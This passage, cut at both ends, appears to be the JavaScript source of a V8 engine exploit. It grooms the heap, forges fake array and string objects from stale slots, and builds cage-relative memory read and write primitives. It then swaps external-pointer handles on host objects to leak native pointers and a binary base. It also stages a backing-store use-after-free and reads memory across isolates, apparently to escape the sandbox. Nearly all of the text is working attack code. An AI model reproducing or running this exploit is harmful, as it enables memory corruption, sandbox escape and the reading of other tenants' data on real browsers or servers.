const finalAddress = (targetRawCapture[0] * 2 + 1) >>> 0;
copyNoBarrier(holder, finalSlot, finalSource);
stale[finalIndex].address = finalAddress;
stale[finalIndex].raw = (finalAddress - 1) >>> 0;
stale[finalIndex].slot = finalSlot;
finalTarget = null;
finalAlignment = null;
finalSource.fill(0);
largeObjectCollectionPressure(requestedOptions?.pressureObjects || 0x10000);

for (const candidate of stale) {
  const retained = (rawSlot(holder, candidate.slot) * 2 + 1) >>> 0;
  if (retained !== candidate.address) {
    throw new Error(
        `collector updated stale slot ${candidate.slot}: ` +
        `0x${candidate.address.toString(16)} -> 0x${retained.toString(16)}`);
  }
}

if (requestedMode === "stale") {
  return {
    report: {
      ok: true,
      stage: "stale-slots",
      staleCount: stale.length,
      first: "0x" + stale[0].address.toString(16),
      last: "0x" + stale[stale.length - 1].address.toString(16),
      pressureChecksum,
    },
  };
}

const PACKED_DOUBLE_MAP_CANDIDATES = [
  0x01015359,
  leakedPackedDoubleMap.map,
  0x008140ad,
].filter((value, index, values) => values.indexOf(value) === index);
const EMPTY_FIXED_ARRAY = 0x000007e5;
const FAKE_LENGTH = 0x400;
const SEQ_ONE_BYTE_STRING_MAP = 0x00000105;
const SLICED_ONE_BYTE_STRING_MAP = 0x000003d5;
const SEQ_ONE_BYTE_DATA_OFFSET = 12;

let forged = null;
let detectorMinimum = 0xffffffff;
let detectorMaximum = 0;
let closestDistance = 0xffffffff;
let closestDataRaw = 0;
let closestLatestHeaderRaw = 0;
let closestStaleRaw = 0;
let closestTrial = -1;
let trial = 0;

for (let round = 0;
     round < 8 && trial < MAX_TRIALS && forged === null; ++round) {
  largeObjectCollectionPressure(requestedOptions?.pressureObjects || 0x10000);
  const roundEnd = Math.min(MAX_TRIALS, trial + TRIALS_PER_ROUND);
  for (; trial < roundEnd; ++trial) {
    const shell = shells[trial];
    const length = shell.length;
    const backingSize = 8 + 8 * length;
    const beforeDetector = makeDetector();
    shell[0] = 1.25;
    const detector = stringMapLeakMode ?
        makePackedDoubleDetector() : makeDetector();
    const beforeDetectorAddress = addressWithPreallocatedSource(
        beforeDetector, oracleSources[trial * 2]);
    const detectorAddress = addressWithPreallocatedSource(
        detector, oracleSources[trial * 2 + 1]);
    const detectorPrefixSize = stringMapLeakMode ? 16 : 0;
    const expectedDetectorDelta =
        16 + backingSize + detectorPrefixSize;
    if (((detectorAddress - beforeDetectorAddress) >>> 0) !==
        expectedDetectorDelta) {
      shells[trial] = null;
      continue;
    }
    if (detectorAddress === 1 || (detectorAddress & 1) !== 1) {
      shells[trial] = null;
      continue;
    }
    detectorMinimum = Math.min(detectorMinimum, detectorAddress);
    detectorMaximum = Math.max(detectorMaximum, detectorAddress);

    const backingRaw =
        ((detectorAddress - 1) - detectorPrefixSize - backingSize) >>> 0;
    const dataRaw = (backingRaw + 8) >>> 0;
    const fakeHeaderSize = stringMapLeakMode ? 20 : 16;
    const latestHeaderRaw =
        (backingRaw + backingSize - fakeHeaderSize) >>> 0;

    for (const candidate of stale) {
      const displacement = (candidate.raw - dataRaw) >>> 0;
      const distance = candidate.raw < dataRaw ? dataRaw - candidate.raw :
          candidate.raw > latestHeaderRaw ?
              candidate.raw - latestHeaderRaw : 0;
      if (distance < closestDistance) {
        closestDistance = distance;
        closestDataRaw = dataRaw;
        closestLatestHeaderRaw = latestHeaderRaw;
        closestStaleRaw = candidate.raw;
        closestTrial = trial;
      }
      if (candidate.raw < dataRaw || candidate.raw > latestHeaderRaw ||
          displacement < 16 || (displacement & 3) !== 0) {
        continue;
      }

      const headerIndex = Math.floor(displacement / 8);
      const headerWordIndex = displacement / 4;
      let stringLeakTargetAddress = 0;
      if (stringMapLeakMode) {
        stringLeakTargetAddress = detectorAddress;
      }
      if (diagnosticStop === "map") {
        void 0;
        logNode.textContent =
            `live-shell=0x${addrof(shell).toString(16)}\n` +
            `candidate=0x${candidate.address.toString(16)}\n`;
        statusNode.textContent = "PASS: emitted live double-array debug print";
        document.title = "PASS 09 map diagnostic";
        throw new Error("map diagnostic stop");
      }
      if (diagnosticStop === "break") {
        void 0;
        void 0;
        throw new Error("break diagnostic stop");
      }
      if (diagnosticStop === "spin") {
        void 0;
        while (true) {}
      }
      if (stringMapLeakMode) {
        writeShellWord(shell, 0, SEQ_ONE_BYTE_STRING_MAP);
        writeShellWord(shell, 1, 0);
        writeShellWord(shell, 2, 0x1fffffff);
        writeShellWord(shell, 3, 0);

        writeShellWord(shell, headerWordIndex, SLICED_ONE_BYTE_STRING_MAP);
        writeShellWord(shell, headerWordIndex + 1, 0);
        writeShellWord(shell, headerWordIndex + 2, 1);
        writeShellWord(shell, headerWordIndex + 3, (dataRaw + 1) >>> 0);
        writeShellWord(shell, headerWordIndex + 4, 0);
      } else {
        writeShellWord(
            shell, headerWordIndex, PACKED_DOUBLE_MAP_CANDIDATES[0]);
        writeShellWord(shell, headerWordIndex + 1, EMPTY_FIXED_ARRAY);
        writeShellWord(shell, headerWordIndex + 2, (backingRaw + 1) >>> 0);
        writeShellWord(shell, headerWordIndex + 3, FAKE_LENGTH * 2);
      }

      chosen.candidate = candidate;
      chosen.shell = shell;
      chosen.length = length;
      chosen.backingRaw = backingRaw;
      chosen.detectorAddress = detectorAddress;
      chosen.headerIndex = headerIndex;
      chosen.headerWordIndex = headerWordIndex;
      chosen.trial = trial;
      chosen.round = round;
      if (diagnosticStop === "geometry") {
        return {
          report: {
            ok: true,
            stage: "groom-geometry",
            fake: "0x" + candidate.address.toString(16),
            backing: "0x" + backingRaw.toString(16),
            data: "0x" + dataRaw.toString(16),
            detector: "0x" + detectorAddress.toString(16),
            backingSize,
            headerIndex,
            headerWordIndex,
            trial,
            round,
          },
        };
      }
      forged = holder[candidate.slot];
      if (requestedMode === "string-fake-load") {
        forged = null;
        holder[candidate.slot] = 0;
        return {
          report: {
            ok: true,
            stage: "string-fake-load",
            target: "0x" + stringLeakTargetAddress.toString(16),
            inner: "0x" + (dataRaw + 1).toString(16),
            outer: "0x" + candidate.address.toString(16),
            headerWordIndex,
            trial,
            round,
          },
        };
      }
      if (requestedMode === "string-type-check") {
        const isString = typeof forged === "string";
        forged = null;
        holder[candidate.slot] = 0;
        return {
          report: {
            ok: true,
            stage: "string-type-check",
            isString,
            outer: "0x" + candidate.address.toString(16),
          },
        };
      }
      if (requestedMode === "string-self-read") {
        const byte = optimizedStringByteAt(forged, 0);
        forged = null;
        holder[candidate.slot] = 0;
        return {
          report: {
            ok: byte === 0,
            stage: "string-self-read",
            byte,
            expected: 0,
          },
        };
      }
      if (stringMapLeakMode) {
        const shellRaw = (stringLeakTargetAddress - 1) >>> 0;
        const baseRaw = (dataRaw + SEQ_ONE_BYTE_DATA_OFFSET) >>> 0;
        for (let byteIndex = 0; byteIndex < 4; ++byteIndex) {
          const targetRaw = (shellRaw + byteIndex) >>> 0;
          const delta = targetRaw - baseRaw;
          if (delta < -0x40000000 || delta > 0x3fffffff) {
            forged = null;
            holder[candidate.slot] = 0;
            throw new Error("string leak target is outside the Smi range");
          }
          writeShellWord(
              shell, headerWordIndex + 4, (delta * 2) >>> 0);
          const byte = optimizedStringByteAt(forged, 0);
          if (!Number.isInteger(byte) || byte < 0 || byte > 0xff) {
            forged = null;
            holder[candidate.slot] = 0;
            throw new Error("invalid byte from forged string: " + byte);
          }
          stringLeakBytes[byteIndex] = byte;
        }
        const map = (stringLeakBytes[0] | (stringLeakBytes[1] << 8) |
                     (stringLeakBytes[2] << 16) |
                     (stringLeakBytes[3] << 24)) >>> 0;
        forged = null;
        holder[candidate.slot] = 0;
        if ((map & 1) !== 1 || map <= 1) {
          throw new Error("invalid leaked packed-double map: 0x" +
                          map.toString(16));
        }
        return {
          report: {
            ok: true,
            stage: "string-map-leak",
            map: "0x" + map.toString(16),
            bytes: Array.from(stringLeakBytes),
            target: "0x" + stringLeakTargetAddress.toString(16),
            inner: "0x" + (dataRaw + 1).toString(16),
            outer: "0x" + candidate.address.toString(16),
            headerWordIndex,
            trial,
            round,
          },
        };
      }
      if (requestedMode === "fake-load") {
        forged = null;
        holder[candidate.slot] = 0;
        return {
          report: {
            ok: true,
            stage: "fake-load",
            fake: "0x" + candidate.address.toString(16),
            backing: "0x" + backingRaw.toString(16),
            headerWordIndex,
            trial,
            round,
          },
        };
      }
      if (requestedMode === "map-array-check" ||
          requestedMode === "map-length-check") {
        const arrayCheck = Array.isArray(forged);
        const lengthCheck = requestedMode === "map-length-check" && arrayCheck ?
            forged.length : null;
        forged = null;
        holder[candidate.slot] = 0;
        return {
          report: {
            ok: true,
            stage: requestedMode,
            candidateMap:
                "0x" + PACKED_DOUBLE_MAP_CANDIDATES[0].toString(16),
            arrayCheck,
            lengthCheck,
            headerWordIndex,
          },
        };
      }
      let discoveredMap = 0;
      for (const map of PACKED_DOUBLE_MAP_CANDIDATES) {
        writeShellWord(shell, headerWordIndex, map);
        writeShellWord(shell, headerWordIndex + 1, EMPTY_FIXED_ARRAY);
        if (isPackedDoubleMapCandidate(forged, shell)) {
          discoveredMap = map;
          break;
        }
      }
      if (discoveredMap === 0) {
        forged = null;
        holder[candidate.slot] = 0;
        throw new Error("packed-double JSArray map not found in search band");
      }
      chosen.map = discoveredMap;
      break;
    }
    if (forged !== null) break;
    shells[trial] = null;
  }
}

if (forged === null) {
  const staleMinimum = Math.min(...stale.map((entry) => entry.address));
  const staleMaximum = Math.max(...stale.map((entry) => entry.address));
  logNode.textContent =
      `stale-count=${stale.length}\n` +
      `stale=0x${staleMinimum.toString(16)}..0x${staleMaximum.toString(16)}\n` +
      `detectors=0x${detectorMinimum.toString(16)}..0x${
          detectorMaximum.toString(16)}\n` +
      `closest-backing=0x${closestDataRaw.toString(16)}..0x${
          closestLatestHeaderRaw.toString(16)}\n` +
      `closest-stale=0x${closestStaleRaw.toString(16)} ` +
      `distance=0x${closestDistance.toString(16)} ` +
      `trial=${closestTrial}\ntrials=${trial}\n`;
  for (const candidate of stale) holder[candidate.slot] = 0;
  throw new Error(
      "no live double backing covered a stale address\n" +
      logNode.textContent);
}
if (forged.length !== FAKE_LENGTH) {
  throw new Error(`forged length mismatch: ${forged.length}`);
}

function retarget(address) {
  writeShellWord(chosen.shell, chosen.headerWordIndex + 2,
                 ((address >>> 0) - 7) >>> 0);
  writeShellWord(chosen.shell, chosen.headerWordIndex + 3, FAKE_LENGTH * 2);
}

function cageRead64(address) {
  retarget(address);
  return doubleToPair(forged[0]);
}

function cageWrite64(address, low, high) {
  retarget(address);
  forged[0] = pairToDouble(low, high);
}

function cageRead32(address) {
  const aligned = (address & ~7) >>> 0;
  retarget(aligned);
  conversionView.setFloat64(0, forged[0], true);
  return conversionView.getUint32((address & 4) === 0 ? 0 : 4, true);
}

function cageWrite32(address, value) {
  const aligned = (address & ~7) >>> 0;
  retarget(aligned);
  conversionView.setFloat64(0, forged[0], true);
  conversionView.setUint32((address & 4) === 0 ? 0 : 4,
                           value >>> 0, true);
  forged[0] = conversionView.getFloat64(0, true);
}

const rwAddress = addrof(rwTarget);
const rwRaw = (rwAddress - 1) >>> 0;
const header = cageRead64(rwRaw);
const fields = cageRead64((rwRaw + 8) >>> 0);
cageWrite64((rwRaw + 8) >>> 0, fields[0], 0x1337 * 2);
if (rwTarget.marker !== 0x1337) {
  throw new Error("cage-relative write verification failed");
}
cageWrite64((rwRaw + 8) >>> 0, fields[0], fields[1]);
if (rwTarget.marker !== 0x123456) {
  throw new Error("cage-relative marker restore failed");
}

if (requestedMode === "jsg-host-finish") {
  if (requestedOptions === null ||
      requestedOptions.finishState === undefined) {
    throw new Error("jsg-host-finish state was not supplied");
  }
  const finishState = requestedOptions.finishState;
  const reclaimMarker = requestedOptions.reclaimMarker;
  const oracleWords = [];
  const reclaimedIndices = [];
  for (let i = 0; i < finishState.pairs.length; ++i) {
    const carrierSlot = (addrof(finishState.pairs[i].carrier) + 27) >>> 0;
    const probeSlot = (addrof(finishState.pairs[i].probe) + 27) >>> 0;
    const carrierHandle = cageRead32(carrierSlot);
    const probeHandle = cageRead32(probeSlot);
    if (carrierHandle === 0 || probeHandle === 0 ||
        (carrierHandle & 0x3f) !== 0 || (probeHandle & 0x3f) !== 0) {
      throw new Error("invalid post-GC JSG handle");
    }
    let value;
    try {
      cageWrite32(carrierSlot, probeHandle);
      cageWrite32(probeSlot, carrierHandle);
      value = finishState.pairs[i].probe.highWaterMark;
    } finally {
      const currentCarrier = cageRead32(carrierSlot);
      const currentProbe = cageRead32(probeSlot);
      cageWrite32(carrierSlot, currentProbe);
      cageWrite32(probeSlot, currentCarrier);
    }
    conversionView.setFloat64(0, value, true);
    const word = conversionView.getBigUint64(0, true);
    oracleWords.push("0x" + word.toString(16));
    if (word === reclaimMarker) reclaimedIndices.push(i);
  }
  for (const candidate of stale) holder[candidate.slot] = 0;
  forged = null;
  return {
    report: {
      ok: true,
      stage: "jsg-host-reclaim-oracle",
      reclaimedIndices,
      oracleWords,
      markerRestored: rwTarget.marker === 0x123456,
    },
  };
}

if (requestedMode === "typed-layout") {
  const typed = sandboxRwState.wordsB;
  const typedRaw = (addrof(typed) - 1) >>> 0;
  const bufferRaw = (addrof(sandboxRwState.bufferB) - 1) >>> 0;
  const viewRaw = (addrof(sandboxRwState.viewB) - 1) >>> 0;
  const words = [];
  const viewWords = [];
  for (let offset = 0; offset <= 0x50; offset += 8) {
    const pair = cageRead64((typedRaw + offset) >>> 0);
    words.push({
      offset: "0x" + offset.toString(16),
      word: "0x" + (BigInt(pair[0]) |
          (BigInt(pair[1]) << 32n)).toString(16),
    });
    const viewPair = cageRead64((viewRaw + offset) >>> 0);
    viewWords.push({
      offset: "0x" + offset.toString(16),
      word: "0x" + (BigInt(viewPair[0]) |
          (BigInt(viewPair[1]) << 32n)).toString(16),
    });
  }
  return {
    report: {
      ok: true,
      stage: "typed-array-layout",
      typedRaw: "0x" + typedRaw.toString(16),
      bufferRaw: "0x" + bufferRaw.toString(16),
      viewRaw: "0x" + viewRaw.toString(16),
      words,
      viewWords,
      markerRestored: true,
    },
  };
}

if (requestedMode === "jsg-host-read") {
  const handleOffsetFromTagged = 27;
  const handleSlot = (object) =>
      (addrof(object) + handleOffsetFromTagged) >>> 0;
  const readHandle = (object) => cageRead32(handleSlot(object));
  const validHandle = (handle) =>
      handle !== 0 && (handle & 0x3f) === 0;

  const pieCarrierHandle = readHandle(jsgHostReadState.pieCarrier);
  const pieSourceHandle = readHandle(jsgHostReadState.pieSource);
  if (!validHandle(pieCarrierHandle) || !validHandle(pieSourceHandle) ||
      pieCarrierHandle === pieSourceHandle) {
    throw new Error("jsg-host-read requires the sandboxed slot-1 EPT ABI");
  }
  let anchorDouble;
  try {
    cageWrite32(handleSlot(jsgHostReadState.pieCarrier), pieSourceHandle);
    cageWrite32(handleSlot(jsgHostReadState.pieSource), pieCarrierHandle);
    anchorDouble = jsgHostReadState.pieCarrier.highWaterMark;
  } finally {
    const currentCarrier = readHandle(jsgHostReadState.pieCarrier);
    const currentSource = readHandle(jsgHostReadState.pieSource);
    cageWrite32(handleSlot(jsgHostReadState.pieCarrier), currentSource);
    cageWrite32(handleSlot(jsgHostReadState.pieSource), currentCarrier);
  }
  conversionView.setFloat64(0, anchorDouble, true);
  const anchor = conversionView.getBigUint64(0, true);
  if (anchor < 0x100000000n ||
      jsgHostReadState.pieSource.toString() !== "jsg_host_read=canary") {
    throw new Error("jsg-host-read static pointer leak failed");
  }
  if (jsgHostReadState.options.expectedAnchor !== 0n &&
      anchor !== jsgHostReadState.options.expectedAnchor) {
    throw new Error(
        "ANCHOR_MISMATCH expected=0x" +
        jsgHostReadState.options.expectedAnchor.toString(16) +
        " actual=0x" + anchor.toString(16));
  }

  const readNativeQword68 = (source) => {
    const carrierHandle = readHandle(jsgHostReadState.pieCarrier);
    const sourceHandle = readHandle(source);
    if (!validHandle(carrierHandle) || !validHandle(sourceHandle) ||
        carrierHandle === sourceHandle) {
      throw new Error("invalid temporary qword-leak handle pair");
    }
    let value;
    try {
      cageWrite32(handleSlot(jsgHostReadState.pieCarrier), sourceHandle);
      cageWrite32(handleSlot(source), carrierHandle);
      value = jsgHostReadState.pieCarrier.highWaterMark;
    } finally {
      const currentCarrier = readHandle(jsgHostReadState.pieCarrier);
      const currentSource = readHandle(source);
      cageWrite32(handleSlot(jsgHostReadState.pieCarrier), currentSource);
      cageWrite32(handleSlot(source), currentCarrier);
    }
    conversionView.setFloat64(0, value, true);
    return conversionView.getBigUint64(0, true);
  };

  let requestEventText = null;
  let requestEvent = null;
  let requestEventPointer = 0n;
  let requestSandboxBase = 0n;
  if (jsgHostReadState.options.stop === "pointer" ||
      jsgHostReadState.options.targetKind === "event" ||
      jsgHostReadState.options.targetKind === "event-neighbor") {
    requestEventText = jsgHostReadState.probeEventText;
    requestEvent = jsgHostReadState.probeEvent;
    requestEventPointer = readNativeQword68(requestEvent);
    requestSandboxBase = requestEventPointer & ~0x1ffffffffn;
    if (requestEventPointer < 0x100000000n ||
        requestEventPointer > 0x00007fffffffffffn ||
        requestEvent.type !== requestEventText) {
      throw new Error("Event backing-pointer leak failed: 0x" +
                      requestEventPointer.toString(16));
    }
    if (isolateIdentifier === null) {
      isolateIdentifier = "0x" + requestSandboxBase.toString(16);
    }
  }

  if (jsgHostReadState.options.stop === "pointer") {
    storedEventPointer = requestEventPointer;
    storedSandboxBase = requestSandboxBase;
    for (const candidate of stale) holder[candidate.slot] = 0;
    forged = null;
    const pointerOnlyReport = {
      ok: true,
      stage: "jsg-sandbox-host-pointer",
      isolateIdentifier,
      anchor: "0x" + anchor.toString(16),
      sandboxEventBuffer: "0x" + requestEventPointer.toString(16),
      sandboxBase: "0x" + requestSandboxBase.toString(16),
      neighborMinus: "0x" +
          (requestEventPointer - 0x200000000n).toString(16),
      neighborPlus: "0x" +
          (requestEventPointer + 0x200000000n).toString(16),
      expectedPrefixHex: "45".repeat(32),
    };
    jsgHostReadKeepAlive.push(
        jsgHostReadState, requestEventText, requestEvent);
    return {
      report: pointerOnlyReport,
      jsgHostReadState: {pointerOnlyReport},
    };
  }

  if ((jsgHostReadState.options.targetKind === "stored" ||
       jsgHostReadState.options.targetKind === "stored-neighbor") &&
      storedEventPointer === 0n) {
    for (const candidate of stale) holder[candidate.slot] = 0;
    forged = null;
    throw new Error("NO_STORED_EVENT_POINTER_IN_THIS_ISOLATE");
  }

  for (const pair of jsgHostReadState.pairs) {
    const carrierHandle = readHandle(pair.carrier);
    const victimHandle = readHandle(pair.victim);
    const oracleHandle = readHandle(pair.oracle);
    if (jsgHostReadState.options.sharedVictim) {
      if (!validHandle(carrierHandle) || !validHandle(victimHandle) ||
          !validHandle(oracleHandle) || carrierHandle === victimHandle) {
        throw new Error("invalid shared-victim EPT handle set");
      }
      cageWrite32(handleSlot(pair.carrier), victimHandle);
      cageWrite32(handleSlot(pair.oracle), victimHandle);
      cageWrite32(handleSlot(pair.victim), carrierHandle);
    } else {
      const oracleVictimHandle = readHandle(pair.oracleVictim);
      if (!validHandle(carrierHandle) || !validHandle(victimHandle) ||
          !validHandle(oracleHandle) || !validHandle(oracleVictimHandle) ||
          carrierHandle === victimHandle ||
          oracleHandle === oracleVictimHandle) {
        throw new Error("invalid Blob EPT handle pair");
      }
      cageWrite32(handleSlot(pair.carrier), victimHandle);
      cageWrite32(handleSlot(pair.victim), carrierHandle);
      cageWrite32(handleSlot(pair.oracle), oracleVictimHandle);
      cageWrite32(handleSlot(pair.oracleVictim), oracleHandle);
    }
  }

  const anchorPage = anchor & ~0xfffn;
  const targetBase = jsgHostReadState.options.fromAnchor ? anchor : anchorPage;
  let target =
      targetBase - BigInt(jsgHostReadState.options.backPages) * 0x1000n +
          BigInt(jsgHostReadState.options.forwardPages) * 0x1000n +
          BigInt(jsgHostReadState.options.within);
  if (jsgHostReadState.options.targetKind === "direct") {
    target = jsgHostReadState.options.directTarget;
  } else if (jsgHostReadState.options.targetKind === "event") {
    target = requestEventPointer;
  } else if (jsgHostReadState.options.targetKind === "event-neighbor") {
    target = requestEventPointer +
        BigInt(jsgHostReadState.options.isolateStride) * 0x200000000n;
  } else if (jsgHostReadState.options.targetKind === "stored") {
    target = storedEventPointer;
  } else if (jsgHostReadState.options.targetKind === "stored-neighbor") {
    target = storedEventPointer +
        BigInt(jsgHostReadState.options.isolateStride) * 0x200000000n;
  }
  if (target < 0x10000n || target > 0x00007fffffffffffn) {
    throw new Error("derived host-read target is non-canonical");
  }

  for (const candidate of stale) holder[candidate.slot] = 0;
  forged = null;
  return {
    report: {
      ok: true,
      stage: "jsg-blob-uaf-ready",
      anchor: "0x" + anchor.toString(16),
      target: "0x" + target.toString(16),
      isolateIdentifier,
      storedSandboxBase: "0x" + storedSandboxBase.toString(16),
      requestSandboxBase: "0x" + requestSandboxBase.toString(16),
      isolateStride: jsgHostReadState.options.isolateStride,
      markerRestored: rwTarget.marker === 0x123456,
    },
    jsgHostReadState: {
      ...jsgHostReadState,
      anchor,
      target,
      isolateIdentifier,
      storedSandboxBase,
      requestEventText,
      requestEvent,
      requestSandboxBase,
    },
  };
}

if (requestedMode === "jsg-alias" || requestedMode === "jsg-native-read" ||
    requestedMode === "jsg-pie") {
  const {destination, source} = jsgAliasState;
  const destinationTagged = addrof(destination);
  const sourceTagged = addrof(source);
  const handleOffsetFromTagged = 27;
  const destinationSlot =
      (destinationTagged + handleOffsetFromTagged) >>> 0;
  const sourceSlot = (sourceTagged + handleOffsetFromTagged) >>> 0;
  const destinationHandle = cageRead32(destinationSlot);
  const sourceHandle = cageRead32(sourceSlot);
  const sandboxedSlot = destinationHandle !== 0 && sourceHandle !== 0 &&
      destinationHandle !== sourceHandle &&
      (destinationHandle & 0x3f) === 0 && (sourceHandle & 0x3f) === 0;
  const rawLowOffsetFromTagged = 23;
  const destinationLowSlot =
      (destinationTagged + rawLowOffsetFromTagged) >>> 0;
  const sourceLowSlot = (sourceTagged + rawLowOffsetFromTagged) >>> 0;
  const destinationLow = cageRead32(destinationLowSlot);
  const sourceLow = cageRead32(sourceLowSlot);
  if (!sandboxedSlot &&
      (destinationLow === sourceLow || destinationHandle === 0 ||
       sourceHandle === 0)) {
    throw new Error("unrecognized JSG slot-1 layout");
  }

  const before = destination.highWaterMark;
  let aliased;
  try {
    if (sandboxedSlot) {
      cageWrite32(destinationSlot, sourceHandle);
      cageWrite32(sourceSlot, destinationHandle);
    } else {
      cageWrite32(destinationLowSlot, sourceLow);
      cageWrite32(sourceLowSlot, destinationLow);
      cageWrite32(destinationSlot, sourceHandle);
      cageWrite32(sourceSlot, destinationHandle);
    }
    aliased = destination.highWaterMark;
  } finally {
    const currentDestinationHandle = cageRead32(destinationSlot);
    const currentSourceHandle = cageRead32(sourceSlot);
    if (sandboxedSlot) {
      cageWrite32(destinationSlot, currentSourceHandle);
      cageWrite32(sourceSlot, currentDestinationHandle);
    } else {
      const currentDestinationLow = cageRead32(destinationLowSlot);
      const currentSourceLow = cageRead32(sourceLowSlot);
      cageWrite32(destinationLowSlot, currentSourceLow);
      cageWrite32(sourceLowSlot, currentDestinationLow);
      cageWrite32(destinationSlot, currentSourceHandle);
      cageWrite32(sourceSlot, currentDestinationHandle);
    }
  }
  const restored = destination.highWaterMark;
  const sourceRestored = requestedMode === "jsg-alias" ?
      source.highWaterMark :
      (requestedMode === "jsg-native-read" ? source.type : source.toString());
  const nativeWord = requestedMode !== "jsg-alias" ? (() => {
    conversionView.setFloat64(0, aliased, true);
    return conversionView.getBigUint64(0, true);
  })() : 0n;
  const validAlias = requestedMode === "jsg-alias" ?
      aliased === 37 && sourceRestored === 37 :
      nativeWord > 0x100000000n &&
      sourceRestored === (requestedMode === "jsg-native-read" ?
          JSG_NATIVE_READ_CANARY : "jsg_pie=canary");
  if (before !== 1 || restored !== 1 || !validAlias) {
    throw new Error(
        `JSG slot alias failed before=${before} aliased=${aliased} ` +
        `restored=${restored} source=${sourceRestored}`);
  }
  return {
    report: {
      ok: true,
      stage: requestedMode === "jsg-native-read" ?
          "jsg-native-word-read" :
          (requestedMode === "jsg-pie" ?
              "jsg-static-pointer-read" :
          (sandboxedSlot ? "jsg-slot1-ept-alias" :
                           "jsg-slot1-raw-alias")),
      slotAbi: sandboxedSlot ? "sandboxed-ept" : "raw-pointer",
      handleOffsetFromTagged,
      destinationHandle: "0x" + destinationHandle.toString(16),
      sourceHandle: "0x" + sourceHandle.toString(16),
      before,
      aliased: requestedMode === "jsg-alias" ? aliased : undefined,
      nativeWord: requestedMode !== "jsg-alias" ?
          "0x" + nativeWord.toString(16) : undefined,
      localBuildDisposerOffset: requestedMode === "jsg-pie" ?
          "0x8949620" : undefined,
      localBuildPieCandidate: requestedMode === "jsg-pie" ?
          "0x" + (nativeWord - 0x8949620n).toString(16) : undefined,
      restored,
      sourceRestored,
      worked: true,
      markerRestored: rwTarget.marker === 0x123456,
    },
  };
}

if (requestedMode === "managed-uaf") {
  const {memory1, memory2, keeper} = managedUafPrerequisites;
  const abiProbeRaw = (addrof(sandboxRwState.bufferA) - 1) >>> 0;
  const abiBackingPair = cageRead64((abiProbeRaw + 0x24) >>> 0);
  const abiBackingBits = BigInt(abiBackingPair[0]) |
      (BigInt(abiBackingPair[1]) << 32n);
  if (abiBackingBits === 0n || (abiBackingBits & 0xffffffn) !== 0n) {
    throw new Error(
        "managed-uaf requires the sandboxed external-pointer ABI");
  }
  const managedRaw = (memory) => {
    const memoryRaw = (addrof(memory) - 1) >>> 0;
    const tagged = cageRead32((memoryRaw + 0x10) >>> 0);
    if ((tagged & 1) === 0) {
      throw new Error("WasmMemoryObject managed_backing_store is not tagged");
    }
    return (tagged - 1) >>> 0;
  };
  const readHandle = (memory) =>
      cageRead32((managedRaw(memory) + 4) >>> 0);
  const writeHandle = (memory, handle) =>
      cageWrite32((managedRaw(memory) + 4) >>> 0, handle);
  const handle1 = readHandle(memory1);
  const handle2 = readHandle(memory2);
  const keeperHandle = readHandle(keeper);
  for (const handle of [handle1, handle2, keeperHandle]) {
    if (handle === 0 || (handle & 0x3f) !== 0) {
      throw new Error("invalid Managed<BackingStore> EPT handle");
    }
  }
  if (handle1 === handle2 || handle1 === keeperHandle ||
      handle2 === keeperHandle) {
    throw new Error("Managed<BackingStore> EPT handles are not distinct");
  }

  const cageWords = sandboxRwState.wordsB;
  const cageWordsRaw = (addrof(cageWords) - 1) >>> 0;
  cageWrite64((cageWordsRaw + 0x20) >>> 0, 0, 0x1ffffe00);
  cageWrite64((cageWordsRaw + 0x28) >>> 0, 0, 0x07ffff80);
  cageWrite64((cageWordsRaw + 0x30) >>> 0, 0, 0x10);
  cageWrite32((cageWordsRaw + 0x38) >>> 0, 0);
  const testIndex = ((rwRaw - 0x1000) >>> 2) >>> 0;
  if ((cageWords[testIndex] >>> 0) !== header[0]) {
    throw new Error("persistent cage Uint32Array validation failed");
  }

  writeHandle(keeper, handle1);
  writeHandle(memory1, handle2);

  for (const candidate of stale) holder[candidate.slot] = 0;
  forged = null;
  return {
    report: {
      ok: true,
      stage: "managed-uaf-cage-ready",
      forgedMap: "0x" + chosen.map.toString(16),
      markerRestored: true,
    },
    managedUafState: {
      ...managedUafPrerequisites,
      cageWords,
      handle1,
      handle2,
      keeperHandle,
    },
  };
}

if (requestedMode === "cage") {
  return {
    report: {
      ok: true,
      stage: "cage-rw",
      preflightAddressA:
          "0x" + preflightAddressA.toString(16),
      preflightAddressB:
          "0x" + preflightAddressB.toString(16),
      fake: "0x" + chosen.candidate.address.toString(16),
      backing: "0x" + chosen.backingRaw.toString(16),
      detector: "0x" + chosen.detectorAddress.toString(16),
      trial: chosen.trial,
      round: chosen.round,
      headerIndex: chosen.headerIndex,
      forgedMap: "0x" + chosen.map.toString(16),
      targetMap: "0x" + header[0].toString(16),
      markerRestored: true,
    },
  };
}

if (requestedMode === "cross-owner" || requestedMode === "cross-read") {
  const DATA_VIEW_DATA_POINTER_OFFSET = 0x28;
  const SANDBOXED_POINTER_SHIFT = 24n;
  const viewARaw = (addrof(sandboxRwState.viewA) - 1) >>> 0;
  const viewBRaw = (addrof(sandboxRwState.viewB) - 1) >>> 0;
  const pointerA = cageRead64(
      (viewARaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);
  const pointerB = cageRead64(
      (viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0);

  function crossPairToBigUint64(pair) {
    return BigInt(pair[0]) | (BigInt(pair[1]) << 32n);
  }
  function crossBigUint64ToPair(value) {
    const narrowed = BigInt.asUintN(64, value);
    return [Number(narrowed & 0xffffffffn),
            Number((narrowed >> 32n) & 0xffffffffn)];
  }
  function crossRetarget(offset) {
    const encoded = BigInt.asUintN(
        64, BigInt(offset) << SANDBOXED_POINTER_SHIFT);
    const pair = crossBigUint64ToPair(encoded);
    cageWrite64((viewBRaw + DATA_VIEW_DATA_POINTER_OFFSET) >>> 0,
                pair[0], pair[1]);
  }
  function crossRead64(offset) {
    crossRetarget(offset);
    return crossPairToBigUint64([
      sandboxDataViewRead(sandboxRwState.viewB, 0) >>> 0,
      sandboxDataViewRead(sandboxRwState.viewB, 4) >>> 0,
    ]);
  }

  try {
    if (requestedMode === "cross-owner") {
      const backingOffset =
          crossPairToBigUint64(pointerA) >> SANDBOXED_POINTER_SHIFT;
      sandboxRwState.viewA.setBigUint64(0, CROSS_ISOLATE_MARKER, true);
      crossOwnerState = sandboxRwState;
      return {
        report: {
          ok: true,
          stage: "cross-isolate-owner",
          backingOffset: "0x" + backingOffset.toString(16),
          ownerViewRaw: "0x" + viewARaw.toString(16),
          marker: "0x" + CROSS_ISOLATE_MARKER.toString(16),
        },
      };
    }

    const offset = BigInt(requestedBack);
    const observed = crossRead64(offset);
    return {
      report: {
        ok: observed === CROSS_ISOLATE_MARKER,
        stage: "cross-isolate-read",
